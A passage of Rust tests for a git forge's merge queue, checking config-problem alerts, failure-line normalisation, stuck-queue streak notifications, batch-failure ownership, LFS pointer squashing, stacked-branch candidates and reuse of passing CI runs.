    /// The fixture with a repo whose main_watchers are linked, and a gateway to hear what they do.
    fn stuck_fixture() -> (crate::testfx::Fx, std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>) {
        let f = fx();
        let (url, got) = stuck_gateway();
        std::fs::write(&f.forge.root.config, format!("[wake]\ngateway = \"{url}\"\n")).unwrap();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "main_watchers = [\"reviewer\"]\n");
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        crate::store::identity_set(&c, "reviewer", crate::wake::WICKET, "spiffe://t/z/wicket-review/a/reviewer").unwrap();
        (f, got)
    }

    #[test]
    fn a_bad_merge_queue_setting_uses_its_default_and_tells_main_watchers_once_per_problem() {
        let (f, got) = stuck_fixture();
        f.commit_file(
            "main",
            Some("main"),
            crate::repoconf::PATH,
            "main_watchers = [\"reviewer\"]\n[merge_queue]\npass_chance = 2.0\nremember = 2\nunknown_key = 1\n",
        );
        f.commit("agent/s", Some("main"), "s");
        f.queue("agent/s");
        step(&f.forge).unwrap();
        let msgs = stuck_messages(&got, 3);
        let mut problems: Vec<String> = msgs.iter().filter(|m| m["body"]["kind"] == "merge_queue_config_problem").filter_map(|m| m["body"]["problem"].as_str().map(str::to_string)).collect();
        problems.sort();
        assert_eq!(problems.len(), 3, "{problems:?}");
        assert!(problems.iter().any(|p| p.contains("pass_chance")), "{problems:?}");
        assert!(problems.iter().any(|p| p.contains("remember")), "{problems:?}");
        assert!(problems.iter().any(|p| p.contains("unknown_key")), "{problems:?}");
        let stats = queue_stats(&f.forge, "r");
        assert_eq!(stats.settings, crate::repoconf::MergeQueueSettings::default(), "bad values fall back to defaults");
        // Reading again, and stepping again, does not tell the same problem twice.
        let _ = queue_stats(&f.forge, "r");
        step(&f.forge).unwrap();
        std::thread::sleep(Duration::from_millis(300));
        let count = got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "merge_queue_config_problem").count();
        assert_eq!(count, 3, "once per distinct problem");
    }

    #[test]
    fn reading_merge_queue_stats_does_not_record_or_tell_a_bad_setting() {
        let (f, got) = stuck_fixture();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "main_watchers = [\"reviewer\"]\n[merge_queue]\npass_chance = 2.0\n");
        let told = |f: &crate::testfx::Fx| -> i64 {
            let c = db(&f.forge).unwrap();
            c.query_row("SELECT COUNT(*) FROM queue_config_told WHERE repo = 'r'", [], |r| r.get(0)).unwrap()
        };
        let config_msgs = |got: &std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>| {
            got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "merge_queue_config_problem").count()
        };
        // Reads see the default in force but record nothing and tell nobody.
        assert_eq!(queue_stats(&f.forge, "r").settings, crate::repoconf::MergeQueueSettings::default(), "reader sees the default");
        assert_eq!(batch_size(&f.forge, "r"), 7, "reader computes with the default");
        assert_eq!(told(&f), 0, "a read leaves queue_config_told empty");
        std::thread::sleep(Duration::from_millis(200));
        assert_eq!(config_msgs(&got), 0, "a read sends nothing");
        // The queue step records and tells once; a second step does not tell again.
        f.commit("agent/s", Some("main"), "s");
        f.queue("agent/s");
        step(&f.forge).unwrap();
        assert_eq!(told(&f), 1, "the step records the bad setting");
        let msgs = stuck_messages(&got, 1);
        assert_eq!(msgs.iter().filter(|m| m["body"]["kind"] == "merge_queue_config_problem").count(), 1, "{msgs:?}");
        assert!(msgs[0]["body"]["problem"].as_str().unwrap_or("").contains("pass_chance"), "{msgs:?}");
        step(&f.forge).unwrap();
        std::thread::sleep(Duration::from_millis(300));
        assert_eq!(told(&f), 1, "still one row");
        assert_eq!(config_msgs(&got), 1, "a second step tells nothing again");
    }

    fn a_failed_note(f: &crate::testfx::Fx, sha: &str, git_ref: &str, run: u64, summary: &str) {
        let n: crate::base::CiNote = serde_json::from_value(serde_json::json!({
            "status": "fail", "run": run, "sha": sha, "ref": git_ref, "started": "2999-01-01T00:00:00Z",
            "log": format!("mf ci log {run}"),
            "jobs": [{ "job": "ci/test", "runs_on": "rust", "status": "fail", "summary": summary }],
        }))
        .unwrap();
        f.forge.write_ci_note(&f.bare, &n).unwrap();
    }

    /// Queue one new branch, let its candidate exist, fail its run with `line`, and step until the
    /// queue drops it: the real path from a queue drop through the streak and its alert.
    fn drop_on_line(f: &crate::testfx::Fx, n: usize, run: u64, line: &str) {
        let branch = format!("agent/mf-7iv-{n}");
        let head = f.commit(&branch, Some("main"), &format!("f-{n}"));
        f.queue(&branch);
        step(&f.forge).unwrap();
        let summary = format!("{line} (run {run}, sha {})", &head[..12]);
        a_failed_note(f, &head, &format!("refs/heads/{branch}"), run, &summary);
        f.main_green();
        step(&f.forge).unwrap();
        let e = f.entry(&branch);
        assert_eq!(e.state, "dropped", "{e:?}");
    }

    fn stuck_messages(got: &std::sync::Arc<std::sync::Mutex<Vec<serde_json::Value>>>, n: usize) -> Vec<serde_json::Value> {
        let deadline = std::time::Instant::now() + Duration::from_secs(30);
        loop {
            let seen = got.lock().unwrap().clone();
            if seen.len() >= n {
                return seen;
            }
            assert!(std::time::Instant::now() < deadline, "only {} queue_stuck message(s): {seen:?}", seen.len());
            std::thread::sleep(Duration::from_millis(50));
        }
    }

    fn streak_row(f: &crate::testfx::Fx) -> (String, i64, i64) {
        let c = db(&f.forge).unwrap();
        c.query_row("SELECT line, count, told FROM queue_streak WHERE repo = 'r'", [], |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?))).unwrap()
    }

    #[test]
    fn a_failure_line_ignores_runs_shas_times_and_paths_with_ids() {
        // The two shapes of wicket's 2026-12-11 incident: packing's tar line, whose temp path and
        // suffix carry a run and a sha, and cargo deny's advisories line, whose run differs.
        let packing = "packing the job: tar: /tmp/mf-3094/.mf-fetched.tar: file changed as we read it (run 3094, sha 1a2b3c4d, at 2026-12-11T08:22:00Z)";
        let packing2 = "packing the job: tar: /tmp/mf-3350/.mf-fetched.tar: file changed as we read it (run 3350, sha 9f8e7d6c, at 2026-12-11T09:00:00Z)";
        let a = normalize_line(packing);
        let b = normalize_line(packing2);
        assert_eq!(a, b, "run, sha, time and path id are not the failure");
        assert!(a.contains("file changed as we read it"), "{a}");
        assert!(!a.contains("3094") && !a.contains("1a2b3c4d") && !a.contains("2026-12-11"), "{a}");
        let deny = normalize_line("step 2 (cargo deny) failed: advisories FAILED (run 3350)");
        let deny2 = normalize_line("step 2 (cargo deny) failed: advisories FAILED (run 3359)");
        assert_eq!(deny, deny2, "the run number is not the failure");
        assert!(deny.contains("advisories FAILED"), "{deny}");
        assert_eq!(
            normalize_line("step 2 (cargo deny) failed: advisories FAILED, run: 3350"),
            normalize_line("step 2 (cargo deny) failed: advisories FAILED, run: 3359"),
            "a run number after a colon is no part of the failure either"
        );
        assert_ne!(a, deny, "different failures stay different");
    }

    #[test]
    fn a_failure_line_ignores_any_sha_after_the_word_sha() {
        // mf-23nd: a random sha prefix with no digit, or eleven digits and a "d" (read as a
        // duration), was kept as it was and split the streak; a_fourth_drop_on_the_same_line flaked.
        let line = |sha: &str| normalize_line(&format!("packing the job: tar: /tmp/mf-203/.mf-fetched.tar: file changed as we read it (run 203, sha {sha})"));
        let usual = line("1a2b3c4d5e6f");
        for sha in ["abcdefabcdef", "12345678901d", "123456789012", "deadbeefcafe", "0000000000000000000000000000000000000000"] {
            assert_eq!(line(sha), usual, "sha {sha}");
        }
        // A word of hex letters elsewhere is still a word.
        assert!(normalize_line("error: defaced bytes").contains("defaced"));
        assert!(normalize_line("took 3d").contains("<time>"), "a duration elsewhere is still a time");
    }

    #[test]
    fn a_failed_batch_tells_its_authors_waits_for_one_to_own_it_and_then_retests_without_bisecting() {
        // mf-26o (Alex 2026-12-12): a batch failed on "missing field git", which named mf-zpy, and
        // the search spent about an hour finding it. Its authors hear first, and one owns it.
        let (f, got) = stuck_fixture();
        f.commit_file("main", Some("main"), crate::repoconf::PATH, "claim_wait_s = 300\n");
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        crate::store::identity_set(&c, "dev1", crate::wake::WICKET, "spiffe://t/z/wicket-dev/a/dev1").unwrap();
        let names = ["agent/mf-1-a", "agent/mf-2-b", "agent/mf-3-c"];
        for b in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
            crate::store::set_branch_owner(&c, "r", &format!("refs/heads/{b}"), "dev1").unwrap();
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let (a, b, top) = (f.entry(names[0]).sha.unwrap(), f.entry(names[1]).sha.unwrap(), f.entry(names[2]).sha.unwrap());
        a_failed_note(&f, &top, "refs/heads/agent/mf-3-c", 41, "missing field `git` in initializer of `Child`");
        f.main_green();
        step(&f.forge).unwrap();
        step(&f.forge).unwrap();
        assert_eq!((f.spooled(&a), f.spooled(&b)), (0, 0), "no search while its authors may own it");
        let e = f.entry(names[1]);
        assert!(e.why.contains("own the failure") && e.why.contains("mf own"), "{}", e.why);
        let told: Vec<serde_json::Value> = stuck_messages(&got, 3).into_iter().filter(|m| m["body"]["kind"] == "batch_failed").collect();
        assert_eq!(told.len(), 3, "each branch's owner hears once, however many steps: {told:?}");
        let body = &told[1]["body"];
        assert_eq!(told[1]["to"], "spiffe://t/z/wicket-dev/a/dev1");
        assert!(body["why"].as_str().unwrap_or("").contains("missing field"), "{body}");
        assert_eq!(body["branches"], serde_json::json!(names), "{body}");
        assert!(body["own"].as_str().unwrap_or("").starts_with("mf own agent/mf-"), "{body}");
        // Owned: b goes with its author's reason, and the rest is retested without it, no search.
        let stranger = Principal { user: "eve".into(), role: Role::Agent, agent: None, repos: None, read_repos: None, expires: None, read_only: false, push: None, no_merge: false };
        assert!(own(&f.forge, &stranger, "r", names[1], "mine").is_err(), "only its queuer or an owner");
        // Its author, told of the failure though the reviewer may have queued it, owns it.
        let dev1 = Principal { user: "dev1".into(), role: Role::Agent, agent: None, repos: None, read_repos: None, expires: None, read_only: false, push: None, no_merge: false };
        let dropped = own(&f.forge, &dev1, "r", names[1], "my Child change broke the test").unwrap();
        assert_eq!(dropped.state, "dropped");
        assert!(dropped.why.contains("its author owned the batch's failure: my Child change"), "{}", dropped.why);
        step(&f.forge).unwrap();
        let rebuilt = f.entry(names[2]).sha.unwrap();
        assert_ne!(rebuilt, top, "c is rebuilt without b");
        assert_eq!((f.spooled(&a), f.spooled(&rebuilt)), (0, 1), "the rest is retested as a batch, not searched");
    }

    #[test]
    fn a_search_steps_failures_are_no_new_failure_to_tell_or_wait_on() {
        // mf-26o review: only the top run's failure tells the authors and waits; a failure the
        // search finds below it neither tells again nor waits again.
        let (f, got) = stuck_fixture();
        let c = crate::store::open(&f.forge.root.dir).unwrap();
        crate::store::identity_set(&c, "dev1", crate::wake::WICKET, "spiffe://t/z/wicket-dev/a/dev1").unwrap();
        let names = ["agent/mf-4-a", "agent/mf-5-b", "agent/mf-6-c", "agent/mf-7-d"];
        for b in names {
            f.commit(b, Some("main"), b.rsplit('-').next().unwrap());
            crate::store::set_branch_owner(&c, "r", &format!("refs/heads/{b}"), "dev1").unwrap();
            f.queue(b);
        }
        step(&f.forge).unwrap();
        let sha = |i: usize| f.entry(names[i]).sha.unwrap();
        let (a, b, top) = (sha(0), sha(1), sha(3));
        a_failed_note(&f, &top, "refs/heads/agent/mf-7-d", 51, "d's batch failed");
        f.main_green();
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&b), 1, "no claim wait: the search starts at once, with the first half");
        // The search's step fails too: the first half has the culprit. No new batch failure.
        a_failed_note(&f, &b, "refs/heads/agent/mf-5-b", 52, "the first half failed too");
        step(&f.forge).unwrap();
        assert_eq!(f.spooled(&a), 1, "the search goes on at once");
        std::thread::sleep(Duration::from_millis(500));
        let told = got.lock().unwrap().iter().filter(|m| m["body"]["kind"] == "batch_failed").count();
        assert_eq!(told, 4, "only the top's failure told its four authors");
        // Kept in mf.db: seen again (after a restart), it is no first sighting.
        assert!(!crate::store::queue_failure_seen(&c, "r", &top, 9_999_999_999).unwrap().0, "not told again after a restart");
    }

    #[test]
    fn three_drops_on_one_line_tell_the_repos_watchers_once() {
        let (f, got) = stuck_fixture();
        for i in 0..3 {
            let run = 100 + i as u64;
            drop_on_line(&f, i, run, &format!("packing the job: tar: /tmp/mf-{run}/.mf-fetched.tar: file changed as we read it"));
        }
        let seen = stuck_messages(&got, 1);
        assert_eq!(seen.len(), 1, "the third drop tells once: {seen:?}");
        assert_eq!(seen[0]["to"], "spiffe://t/z/wicket-review/a/reviewer", "{seen:?}");
        let body = &seen[0]["body"];
        assert_eq!((body["kind"].as_str(), body["repo"].as_str(), body["branch"].as_str()), (Some("queue_stuck"), Some("r"), Some("main")), "{body}");
        assert!(body["line"].as_str().unwrap_or("").contains("file changed as we read it"), "{body}");
        assert_eq!(body["runs"], serde_json::json!([100, 101, 102]), "{body}");
        assert_eq!(body["drops"], 3, "{body}");
        assert_eq!(body["candidates"].as_array().unwrap().len(), 3, "{body}");
        assert!(body["summary"].as_str().unwrap_or("").contains("not the candidates' own"), "{body}");
    }

    #[test]
    fn a_stuck_queue_tells_the_owner_through_notify_toml() {
        let (f, _got) = stuck_fixture();
        let out = f.d.path().join("notify.out");
        let script = f.d.path().join("notify.sh");
        std::fs::write(&script, "#!/bin/sh\nprintf '[%s %s]\\n' \"$MF_EVENT\" \"$MF_REPO\" >> \"$1\"\ncat >> \"$1\"\n").unwrap();
        std::fs::write(f.forge.root.dir.join("notify.toml"), format!("command = [\"sh\", {:?}, {:?}]\n", script.to_str().unwrap(), out.to_str().unwrap())).unwrap();
        for i in 0..3 {
            let run = 150 + i as u64;
            drop_on_line(&f, i, run, &format!("packing the job: tar: /tmp/mf-{run}/.mf-fetched.tar: file changed as we read it"));
        }
        let deadline = std::time::Instant::now() + Duration::from_secs(30);
        let text = loop {
            let text = std::fs::read_to_string(&out).unwrap_or_default();
            if text.contains("[queue_stuck r]") && text.contains("file changed as we read it") && text.contains("runs: 150, 151, 152") {
                break text;
            }
            assert!(std::time::Instant::now() < deadline, "notify.toml got only: {text:?}");
            std::thread::sleep(Duration::from_millis(50));
        };
        assert!(text.contains("dropped 3 candidates in a row") && text.contains("not the candidates' own"), "{text}");
        assert!(text.contains("agent/mf-7iv-0") && text.contains("agent/mf-7iv-2"), "the candidates are named: {text}");
    }

    #[test]
    fn a_fourth_drop_on_the_same_line_does_not_tell_again() {
        let (f, got) = stuck_fixture();
        for i in 0..3 {
            let run = 200 + i as u64;
            drop_on_line(&f, i, run, &format!("packing the job: tar: /tmp/mf-{run}/.mf-fetched.tar: file changed as we read it"));
        }
        let seen = stuck_messages(&got, 1);
        assert_eq!(seen.len(), 1, "once per streak: {seen:?}");
        // A new server on the same root is a restart: it reads the streak from mf.db and does not
        // tell again on the fourth drop.
        let restarted = Forge::new(f.forge.root.clone());
        let branch = "agent/mf-7iv-restart";
        let head = f.commit(branch, Some("main"), "f-restart");
        add(&restarted, &f.owner, "r", &[branch.to_string()], true).unwrap();
        step(&restarted).unwrap();
        let run = 203;
        a_failed_note(&f, &head, &format!("refs/heads/{branch}"), run, &format!("packing the job: tar: /tmp/mf-{run}/.mf-fetched.tar: file changed as we read it (run {run}, sha {})", &head[..12]));
        f.main_green();
        step(&restarted).unwrap();
        let e = load(&restarted).unwrap().into_iter().filter(|e| e.git_ref == format!("refs/heads/{branch}")).max_by_key(|e| e.id).unwrap();
        assert_eq!(e.state, "dropped", "{e:?}");
        assert_eq!(got.lock().unwrap().len(), 1, "after a restart the fourth drop keeps quiet");
        let (_, count, told) = streak_row(&f);
        assert_eq!((count, told), (4, 1), "the streak is kept, and already told");
    }

    #[test]
    fn a_merge_between_drops_starts_the_streak_again() {
        let (f, got) = stuck_fixture();
        let line = "packing the job: tar: ./.mf-fetched.tar: file changed as we read it";
        drop_on_line(&f, 0, 300, line);
        drop_on_line(&f, 1, 301, line);
        let good = f.commit("agent/mf-7iv-good", Some("main"), "good");
        f.note_on(&good, "refs/heads/agent/mf-7iv-good", "pass", 400, "2999-01-01T00:00:00Z");
        f.queue("agent/mf-7iv-good");
        step(&f.forge).unwrap();
        step(&f.forge).unwrap();
        assert_eq!(f.entry("agent/mf-7iv-good").state, "merged");
        // The work tree's main is where the fixture's next branch starts: follow the merge.
        let merged = f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", "main"]);
        f.git(&["checkout", "-q", "-B", "main", &merged]);
        // The two before the merge don't count toward the next streak.
        drop_on_line(&f, 2, 302, line);
        assert_eq!(streak_row(&f).1, 1, "a merge began the streak again");
        drop_on_line(&f, 3, 303, line);
        assert_eq!(streak_row(&f).1, 2);
        assert!(got.lock().unwrap().is_empty(), "two after the merge don't tell yet");
        drop_on_line(&f, 4, 304, line);
        let seen = stuck_messages(&got, 1);
        assert_eq!(seen[0]["body"]["runs"], serde_json::json!([302, 303, 304]), "only the drops after the merge: {:?}", seen[0]);
        assert_eq!(seen[0]["body"]["drops"], 3, "{:?}", seen[0]);
    }

    #[test]
    fn drops_on_different_lines_do_not_count_together() {
        let (f, got) = stuck_fixture();
        let line_a = "packing the job: tar: ./.mf-fetched.tar: file changed as we read it";
        let line_b = "step 2 (cargo deny) failed: advisories FAILED";
        let line_c = "link failed: no space left on device";
        drop_on_line(&f, 0, 500, line_a);
        drop_on_line(&f, 1, 501, line_b);
        drop_on_line(&f, 2, 502, line_c);
        let (kept, count, told) = streak_row(&f);
        assert!(kept.contains("no space left on device"), "{kept}");
        assert_eq!((count, told), (1, 0), "a different line starts a new streak, not a third drop");
        assert!(got.lock().unwrap().is_empty(), "three different lines tell nobody");
        // A run of three on A now does, and names only that run.
        drop_on_line(&f, 3, 503, line_a);
        drop_on_line(&f, 4, 504, line_a);
        assert_eq!(streak_row(&f).1, 2);
        drop_on_line(&f, 5, 505, line_a);
        let seen = stuck_messages(&got, 1);
        assert_eq!(seen[0]["body"]["runs"], serde_json::json!([503, 504, 505]), "{:?}", seen[0]);
        assert_eq!(seen[0]["body"]["drops"], 3, "{:?}", seen[0]);
    }

    #[test]
    fn a_drop_that_cannot_read_main_continues_the_streak_instead_of_splitting_it() {
        // mf-7y6: under load, one drop's main read came back empty, so a run of two on one line
        // looked like a new streak (1) instead of a continuation (2). Make that read fail: a repo
        // whose main cannot be read is no evidence that main moved.
        let f = fx();
        let line = "link failed: no space left on device";
        let c = db(&f.forge).unwrap();
        save_streak(
            &c,
            "r",
            &Streak { line: normalize_line(line), sample: line.into(), count: 1, drops: vec![], base: "the-main-before".into(), told: false },
        )
        .unwrap();
        drop(c);
        let o = std::process::Command::new("git").args(["--git-dir", f.bare.to_str().unwrap(), "update-ref", "-d", MAIN]).output().unwrap();
        assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
        let e = Entry { repo: "r".into(), git_ref: "refs/heads/agent/mf-7y6".into(), by: "x".into(), on_behalf_of: None, added: String::new(), state: "dropped".into(), why: String::new(), sha: None, base: None, head: None, approved: None, retests: 0, died: 0, id: 0, first: false };
        let more = serde_json::json!({ "run": 506, "jobs": [{ "job": "ci/test", "status": "fail", "summary": line }] });
        record_drop(&f.forge, "r", &f.bare, &e, &more);
        let (kept, count, told) = streak_row(&f);
        assert!(kept.contains("no space left on device"), "{kept}");
        assert_eq!((count, told), (2, 0), "a drop whose main could not be read continues the streak");
    }

    #[test]
    fn a_streak_that_began_before_main_could_be_read_keeps_going_when_it_can() {
        // mf-7y6: if a loaded box cannot read main for the first drop of a streak, its base is
        // empty; when a later read succeeds, that is the first known base, not main moving. The
        // old code compared "" with the new main and started the streak again at one.
        let f = fx();
        let line = "link failed: no space left on device";
        let main = git::resolve(&f.bare, MAIN).unwrap().unwrap();
        let o = std::process::Command::new("git").args(["--git-dir", f.bare.to_str().unwrap(), "update-ref", "-d", MAIN]).output().unwrap();
        assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
        let e = Entry { repo: "r".into(), git_ref: "refs/heads/agent/mf-7y6".into(), by: "x".into(), on_behalf_of: None, added: String::new(), state: "dropped".into(), why: String::new(), sha: None, base: None, head: None, approved: None, retests: 0, died: 0, id: 0, first: false };
        let more = serde_json::json!({ "run": 506, "jobs": [{ "job": "ci/test", "status": "fail", "summary": line }] });
        record_drop(&f.forge, "r", &f.bare, &e, &more);
        assert_eq!(streak_row(&f).1, 1, "the first drop starts the streak with no readable main");
        let o = std::process::Command::new("git").args(["--git-dir", f.bare.to_str().unwrap(), "update-ref", MAIN, &main]).output().unwrap();
        assert!(o.status.success(), "{}", String::from_utf8_lossy(&o.stderr));
        record_drop(&f.forge, "r", &f.bare, &e, &more);
        let (kept, count, told) = streak_row(&f);
        assert!(kept.contains("no space left on device"), "{kept}");
        assert_eq!((count, told), (2, 0), "the first readable main sets the base without starting the streak again");
    }

    /// The fixture's LFS store, configured by a real [lfs] in its mf.toml and backed by the fake S3.
    fn lfs_fixture(f: &crate::testfx::Fx, s3: &crate::testfx::FakeS3) -> crate::lfs::Lfs {
        let secret = f.d.path().join("lfs.secret");
        std::fs::write(&secret, "s").unwrap();
        std::fs::write(
            f.forge.root.config.clone(),
            format!(
                "[lfs]\ncache_gb = 1\nmax_object_mb = 8\n[lfs.s3]\nendpoint = \"{}\"\nbucket = \"b\"\nregion = \"r\"\nprefix = \"mf/\"\naccess_key_id = \"k\"\nsecret_file = \"{}\"\n",
                s3.url,
                secret.display()
            ),
        )
        .unwrap();
        let cfg = crate::lfs::LfsConfig::load(&f.forge.root).unwrap().unwrap();
        crate::lfs::Lfs::new(cfg.clone(), crate::s3::Client::new(cfg.s3).unwrap(), f.forge.root.dir.clone())
    }

    #[test]
    fn an_lfs_pointer_is_squashed_onto_main_and_its_object_still_downloads_with_no_new_upload() {
        // mf-1l2.2: the queue squashes commits, not LFS objects. The branch's own upload recorded
        // the oid for the repo; the squash moves the pointer blob, and main serves the object.
        let f = fx();
        let s3 = crate::testfx::fake_s3();
        let l = lfs_fixture(&f, &s3);
        let body = b"a branch's LFS object\n".repeat(100);
        let oid = hex::encode(sha2::Sha256::digest(&body));
        l.upload("r", &oid, body.len() as u64, &mut std::io::Cursor::new(&body)).unwrap();
        let pointer = format!("version https://git-lfs.github.com/spec/v1\noid sha256:{oid}\nsize {}\n", body.len());
        f.commit("agent/lfs", Some("main"), "first");
        let head = f.commit_file("agent/lfs", None, "data/big.bin", &pointer);
        let puts = s3.puts.load(std::sync::atomic::Ordering::SeqCst);
        f.queue("agent/lfs");
        step(&f.forge).unwrap();
        let e = f.entry("agent/lfs");
        assert_eq!(e.state, "rebased", "{e:?}");
        let cand = e.sha.unwrap();
        assert_ne!(cand, head, "two commits are squashed into a candidate");
        assert_eq!(crate::git::read_blob(&f.bare, &format!("{cand}:data/big.bin")).unwrap().as_deref(), Some(pointer.as_str()));
        f.note(&cand, "pass", 1, "2999-01-01T00:00:00Z");
        step(&f.forge).unwrap();
        let e = f.entry("agent/lfs");
        assert_eq!((e.state.as_str(), e.sha.as_deref()), ("merged", Some(cand.as_str())), "{e:?}");
        let main = f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", "main"]);
        assert_eq!(main, cand, "main holds the squash");
        assert_eq!(crate::git::read_blob(&f.bare, &format!("{main}:data/big.bin")).unwrap().as_deref(), Some(pointer.as_str()));
        assert_eq!(s3.puts.load(std::sync::atomic::Ordering::SeqCst), puts, "the squash and merge upload no object");
        // The cache emptied: what main's pointer names still comes from the store, for this repo.
        std::fs::remove_dir_all(f.forge.root.dir.join("lfs/cache")).unwrap();
        let (mut file, size) = l.download("r", &oid).unwrap();
        let mut got = Vec::new();
        std::io::Read::read_to_end(&mut file, &mut got).unwrap();
        assert_eq!((size as usize, got), (body.len(), body));
    }

    #[test]
    fn a_branch_stacked_on_another_in_one_batch_goes_on_its_candidate_without_conflict() {
        // mf-uar, 2026-12-09: mf-t50.4 (stacked on mf-t50.3) was dropped "conflicts with main" on
        // every try. The lower branch's commits and its squashed candidate brought the same
        // changes twice, and an edit next to them conflicted.
        let f = fx();
        let w = |body: &str| std::fs::write(f.d.path().join("w/f.txt"), body).unwrap();
        f.git(&["checkout", "-q", "main"]);
        w("1\n2\n3\n4\n");
        f.commit("main", None, "m0");
        f.git(&["checkout", "-q", "-B", "agent/a", "main"]);
        w("1\n2a\n3\n4\n");
        f.commit("agent/a", None, "a1");
        w("1\n2b\n3\n4\n");
        f.commit("agent/a", None, "a2");
        f.git(&["checkout", "-q", "-B", "agent/b", "agent/a"]);
        w("1\n2b\n3b\n4\n");
        let b_head = f.commit("agent/b", None, "b1");
        f.queue("agent/a");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let (a, b) = (f.entry("agent/a"), f.entry("agent/b"));
        assert_eq!((a.state.as_str(), b.state.as_str()), ("rebased", "rebased"), "{a:?} {b:?}");
        let (ac, bc) = (a.sha.unwrap(), b.sha.unwrap());
        assert_eq!(f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", &format!("{bc}^")]), ac, "b's candidate sits on a's");
        assert_eq!(crate::git::read_blob(&f.bare, &format!("{bc}:f.txt")).unwrap().as_deref(), Some("1\n2b\n3b\n4\n"));
        assert_eq!(crate::git::read_blob(&f.bare, &format!("{bc}:b1")).unwrap().as_deref(), crate::git::read_blob(&f.bare, &format!("{b_head}:b1")).unwrap().as_deref());
        // Its message is its own commits', not a's again.
        let msg = f.git(&["--git-dir", f.bare.to_str().unwrap(), "log", "-1", "--format=%B", &bc]);
        assert!(msg.starts_with("b1") && !msg.contains("a1") && !msg.contains("a2"), "{msg}");
    }

    #[test]
    fn a_branch_stacked_on_an_earlier_entry_holds_only_its_own_commits() {
        // mf-gxe, 2026-12-09: mf-7ki sat on mf-em5 with mf-gc2 and mf-j9m queued between them, and
        // was dropped "conflicts with main": its squash used only the entry directly below as the
        // merge base, so the changes the entries between already carried came in again.
        let f = fx();
        let w = |body: &str| std::fs::write(f.d.path().join("w/f.txt"), body).unwrap();
        f.git(&["checkout", "-q", "main"]);
        w("1\n2\n3\n4\n");
        f.commit("main", None, "m0");
        f.git(&["checkout", "-q", "-B", "agent/a", "main"]);
        w("1\n2a\n3\n4\n");
        f.commit("agent/a", None, "a1");
        w("1\n2b\n3\n4\n");
        f.commit("agent/a", None, "a2");
        // c is unrelated to a: it branches from main and adds a file of its own.
        f.git(&["checkout", "-q", "-B", "agent/c", "main"]);
        f.commit("agent/c", None, "c1");
        f.git(&["checkout", "-q", "-B", "agent/b", "agent/a"]);
        w("1\n2b\n3b\n4\n");
        f.commit("agent/b", None, "b1");
        f.queue("agent/a");
        f.queue("agent/c");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let (a, c, b) = (f.entry("agent/a"), f.entry("agent/c"), f.entry("agent/b"));
        assert_eq!((a.state.as_str(), c.state.as_str(), b.state.as_str()), ("rebased", "rebased", "rebased"), "{a:?} {c:?} {b:?}");
        let (ac, cc, bc) = (a.sha.unwrap(), c.sha.unwrap(), b.sha.unwrap());
        assert_eq!(f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", &format!("{cc}^")]), ac, "c's candidate sits on a's");
        assert_eq!(f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", &format!("{bc}^")]), cc, "b's candidate sits on c's");
        assert_eq!(crate::git::read_blob(&f.bare, &format!("{bc}:f.txt")).unwrap().as_deref(), Some("1\n2b\n3b\n4\n"));
        // Its message is its own commits', not a's again through c's candidate.
        let msg = f.git(&["--git-dir", f.bare.to_str().unwrap(), "log", "-1", "--format=%B", &bc]);
        assert!(msg.starts_with("b1") && !msg.contains("a1") && !msg.contains("a2"), "{msg}");
    }

    #[test]
    fn a_candidate_with_the_heads_tree_reuses_the_heads_pass() {
        // mf-cnx: a branch that merged main in and added fix-ups is squashed to a candidate with
        // the same files as its head. Its head's passing run tested exactly those files, so the
        // candidate reuses it instead of spending another CI run.
        let f = fx();
        f.commit("agent/b", Some("main"), "b1");
        let head = f.commit("agent/b", Some("agent/b"), "b2");
        f.note_on(&head, "refs/heads/agent/b", "pass", 11, "2999-01-01T00:00:00Z");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!(e.state, "rebased", "{e:?}");
        let cand = e.sha.clone().unwrap();
        assert_ne!(cand, head, "two commits are squashed into a candidate");
        assert_eq!(
            f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", &format!("{cand}^{{tree}}")]),
            f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", &format!("{head}^{{tree}}")]),
            "the candidate holds the head's files"
        );
        assert_eq!(f.spooled(&cand), 0, "its head's pass counts: no run of its own");
        let n = f.forge.ci_note(&f.bare, &cand).unwrap().unwrap();
        assert_eq!((n.status.as_str(), n.sha.as_str()), ("pass", cand.as_str()));
        let summary = n.summary.unwrap_or_default();
        assert!(summary.contains(&format!("passed as its branch head {}", &head[..12])) && summary.contains("the same tree"), "{summary}");
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        assert_eq!((e.state.as_str(), e.sha.as_deref()), ("merged", Some(cand.as_str())), "{e:?}");
        assert_eq!(f.git(&["--git-dir", f.bare.to_str().unwrap(), "rev-parse", "main"]), cand);
    }

    #[test]
    fn a_merge_queue_only_workflow_keeps_the_candidate_running_even_with_the_heads_tree() {
        // The branch's push didn't run `on: merge_queue` jobs, so its pass says nothing about them.
        let f = fx();
        f.commit("agent/b", Some("main"), "b1");
        let head = f.commit_file("agent/b", None, ".mf/workflows/full.yml", "on:\n  merge_queue: {}\njobs:\n  q:\n    steps:\n      - run: 'true'\n");
        f.note_on(&head, "refs/heads/agent/b", "pass", 12, "2999-01-01T00:00:00Z");
        f.queue("agent/b");
        step(&f.forge).unwrap();
        let e = f.entry("agent/b");
        let cand = e.sha.clone().unwrap();
        assert_eq!(e.state, "rebased", "{e:?}");
